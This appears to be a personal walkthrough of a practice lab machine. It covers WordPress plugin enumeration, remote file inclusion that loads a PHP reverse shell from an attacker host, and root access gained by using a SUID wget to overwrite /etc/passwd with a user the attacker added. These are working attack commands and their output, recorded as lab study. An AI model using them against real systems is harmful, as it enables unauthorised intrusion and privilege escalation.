## Initial Foothold

Port scan `http://192.168.234.23/`
```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
| http-methods: 
|_  Supported Methods: OPTIONS HEAD GET POST
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.29 (Ubuntu)
```
Ports
- 80(web) - apache default page. Feroxbuster. Wordpress site and secret.zip.
```
200      GET        1l        1w       14c http://192.168.189.23/info.php
200      GET      375l      964w    10918c http://192.168.189.23/index.html
301      GET        9l       28w      320c http://192.168.189.23/wordpress => http://192.168.189.23/wordpress/
200      GET      375l      964w    10918c http://192.168.189.23/
200      GET        1l        6w      362c http://192.168.189.23/secret.zip
```

Zip file has a password so tried to crack it by using zip2john. Failed.
```
┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ unzip secret.zip 
Archive:  secret.zip
[secret.zip] link.txt password: 
   skipping: link.txt                incorrect password

┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ zip2john secret.zip > secret.hash     
ver 2.0 efh 5455 efh 7875 secret.zip/link.txt PKZIP Encr: TS_chk, cmplen=79, decmplen=209, crc=D8EC1E84 ts=382A cs=382a type=8

┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ john -w=/usr/share/wordlists/rockyou.txt secret.hash 
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:00:01 DONE (2026-12-14 08:58) 0g/s 7924Kp/s 7924Kc/s 7924KC/s "2parrow"..*7¡Vamos!
Session completed. 
```

```
┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ wpscan --url http://192.168.234.23/wordpress/ --plugins-detection aggressive --disable-tls-checks 

[+] gwolle-gb
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/gwolle-gb/
 | Last Updated: 2026-12-11T15:29:00.000Z
 | Readme: http://192.168.234.23/wordpress/wp-content/plugins/gwolle-gb/readme.txt
 | [!] The version is out of date, the latest version is 5.2.0
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/gwolle-gb/, status: 200
 |
 | Version: 1.5.3 (100% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/gwolle-gb/readme.txt
 | Confirmed By: Readme - ChangeLog Section (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/gwolle-gb/readme.txt


┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ wpscan --url http://192.168.234.23/wordpress/ --usernames admin --passwords /usr/share/wordlists/rockyou.txt -t 100 --disable-tls-checks

[+] mail-masta
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/mail-masta/
 | Latest Version: 1.0 (up to date)
 | Last Updated: 2014-09-19T07:52:00.000Z
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 1.0 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/mail-masta/readme.txt

[+] reflex-gallery
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/reflex-gallery/
 | Last Updated: 2021-03-10T02:38:00.000Z
 | [!] The version is out of date, the latest version is 3.1.7
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 3.1.3 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/reflex-gallery/readme.txt

[+] site-editor
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/site-editor/
 | Latest Version: 1.1.1 (up to date)
 | Last Updated: 2017-05-02T23:34:00.000Z
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 1.1.1 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/site-editor/readme.txt

[+] slideshow-gallery
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/slideshow-gallery/
 | Last Updated: 2026-06-10T16:16:00.000Z
 | [!] The version is out of date, the latest version is 1.8.6
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 1.4.6 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/slideshow-gallery/readme.txt

[+] wp-easycart-data
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/wp-easycart-data/
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | The version could not be determined.

[+] wp-support-plus-responsive-ticket-system
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/wp-support-plus-responsive-ticket-system/
 | Last Updated: 2019-09-03T07:57:00.000Z
 | [!] The version is out of date, the latest version is 9.1.2
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 7.1.3 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/wp-support-plus-responsive-ticket-system/readme.txt

[+] wp-symposium
 | Location: http://192.168.234.23/wordpress/wp-content/plugins/wp-symposium/
 | Last Updated: 2015-08-21T12:36:00.000Z
 | [!] The version is out of date, the latest version is 15.8.1
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 15.1 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.234.23/wordpress/wp-content/plugins/wp-symposium/readme.txt


┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ wpscan --url http://192.168.234.23/wordpress --enumerate ap,u,t --disable-tls-checks      
[i] User(s) Identified:

[+] admin
 | Found By: Author Posts - Author Pattern (Passive Detection)
 | Confirmed By:
 |  Rss Generator (Passive Detection)
 |  Wp Json Api (Aggressive Detection)
 |   - http://192.168.234.23/wordpress/index.php/wp-json/wp/v2/users/?per_page=100&page=1
 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] aarti
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)


```

WordPress Plugin Gwolle Guestbook 1.5.3 - 'abspath' Unauthenticated Remote File Inclusion (RFI) 
WordPress Plugin Slideshow Gallery 1.4.6 - Authenticated Arbitrary File Upload 
WordPress Plugin Mail Masta 1.0 - 'pl' Local File Inclusion (LFI)
WordPress Plugin Mail Masta 1.0 - Multiple SQL Injections (SQLi) 
WordPress Plugin Site Editor <= 1.1.1 - 'ajax_path' Local File Inclusion (LFI)
WordPress Plugin Reflex Gallery 3.1.3 - 'php.php' Arbitrary File Upload / Remote Code Execution (RCE) 
WordPress Plugin WP Symposium 15.1 - 'show' SQL Injection (SQLi)
WordPress Plugin WP Support Plus Responsive Ticket System 7.1.3 - 'loginGuestFacebook' Authentication Bypass / Privilege Escalation

So many exploits with the above plugins. Tried WordPress Plugin Reflex Gallery 3.1.3 - 'php.php' Arbitrary File Upload / Remote Code Execution with an online github script that I found.
https://gist.github.com/scorpio87/ebeeadbdfb3f70786448
Used pentestmonkey php-reverse-shell.php as payload. Failed.
```
┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ php exploit.php http://192.168.234.23/wordpress php-reverse-shell.php 
[+]  Wordpress Plugin Reflex Gallery - Arbitrary File Upload
Vulnerability

02:12:44 [INFO][0]:: HTTP/1.1 404 Not Found
02:12:44 [INFO][Date]:: Mon, 14 Dec 2026 14:41:44 GMT
02:12:44 [INFO][Server]:: Apache/2.4.29 (Ubuntu)
02:12:44 [INFO][Content-Length]:: 276
02:12:44 [INFO][Connection]:: close
02:12:44 [INFO][Content-Type]:: text/html; charset=iso-8859-1

02:12:44 [INFO][COD]:: [-] NOT VULL
02:12:44 [INFO][SHELL]:: [-] ERROR!                                           
```

Rename the shell to wp-load.php to use WordPress Plugin Gwolle Guestbook 1.5.3 - 'abspath' Unauthenticated Remote File Inclusion (RFI) 
```
┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ mv php-reverse-shell.php wp-load.php
```

Enter this url on the webpage to trigger the RFI. Obtain shell.
```
http://192.168.234.23/wordpress/wp-content/plugins/gwolle-gb/frontend/captcha/ajaxresponse.php?abspath=http://192.168.45.235/
```
## Privesc
- `sudo -l` - didnt try
- Check SUID - wget 
- Check capabilities - didnt try


Create a password with user hacker. Create passwd file which is the same as /etc/passwd on target machine and add new user to the very bottom.
```
┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ openssl passwd -1 -salt hacker password123
$1$hacker$maoVUGb6XNp03USLr9Oqq1

┌──(kali㉿kali)-[~/offsec/hawordy]
└─$ nano passwd                 
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
syslog:x:102:106::/home/syslog:/usr/sbin/nologin
messagebus:x:103:107::/nonexistent:/usr/sbin/nologin
_apt:x:104:65534::/nonexistent:/usr/sbin/nologin
uuidd:x:105:111::/run/uuidd:/usr/sbin/nologin
avahi-autoipd:x:106:112:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologin
usbmux:x:107:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
dnsmasq:x:108:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
rtkit:x:109:114:RealtimeKit,,,:/proc:/usr/sbin/nologin
cups-pk-helper:x:110:116:user for cups-pk-helper service,,,:/home/cups-pk-helper:/usr/sbin/nologin
speech-dispatcher:x:111:29:Speech Dispatcher,,,:/var/run/speech-dispatcher:/bin/false
whoopsie:x:112:117::/nonexistent:/bin/false
kernoops:x:113:65534:Kernel Oops Tracking Daemon,,,:/:/usr/sbin/nologin
saned:x:114:119::/var/lib/saned:/usr/sbin/nologin
pulse:x:115:120:PulseAudio daemon,,,:/var/run/pulse:/usr/sbin/nologin
avahi:x:116:122:Avahi mDNS daemon,,,:/var/run/avahi-daemon:/usr/sbin/nologin
colord:x:117:123:colord colour management daemon,,,:/var/lib/colord:/usr/sbin/nologin
hplip:x:118:7:HPLIP system user,,,:/var/run/hplip:/bin/false
geoclue:x:119:124::/var/lib/geoclue:/usr/sbin/nologin
gnome-initial-setup:x:120:65534::/run/gnome-initial-setup/:/bin/false
gdm:x:121:125:Gnome Display Manager:/var/lib/gdm3:/bin/false
raj:x:1000:1000:raj,,,:/home/raj:/bin/bash
mysql:x:122:128:MySQL Server,,,:/nonexistent:/bin/false
sshd:x:124:65534::/run/sshd:/usr/sbin/nologin
hacker:$1$hacker$maoVUGb6XNp03USLr9Oqq1:0:0:root:/root:/bin/bash
```

On target machine
```
www-data@ubuntu:/tmp$ /usr/bin/wget http://192.168.45.235/passwd -O /etc/passwd
--2026-12-14 07:12:51--  http://192.168.45.235/passwd
Connecting to 192.168.45.235:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 2565 (2.5K) [application/octet-stream]
Saving to: '/etc/passwd'

www-data@ubuntu:/tmp$ su hacker
Password: password123
root@ubuntu:/tmp# whoami
root
```


### Did not work
```
www-data@ubuntu:/home/raj$ TF=$(mktemp)  
www-data@ubuntu:/home/raj$ chmod +x $TF  
www-data@ubuntu:/home/raj$ echo -e '#!/bin/sh\n/bin/sh 1>&0' > $TF  
www-data@ubuntu:/home/raj$ wget --use-askpass=$TF 0  
$ whoami  
www-data  
$ cd /root  
/bin/sh: 2: cd: can't cd to /root  
$
```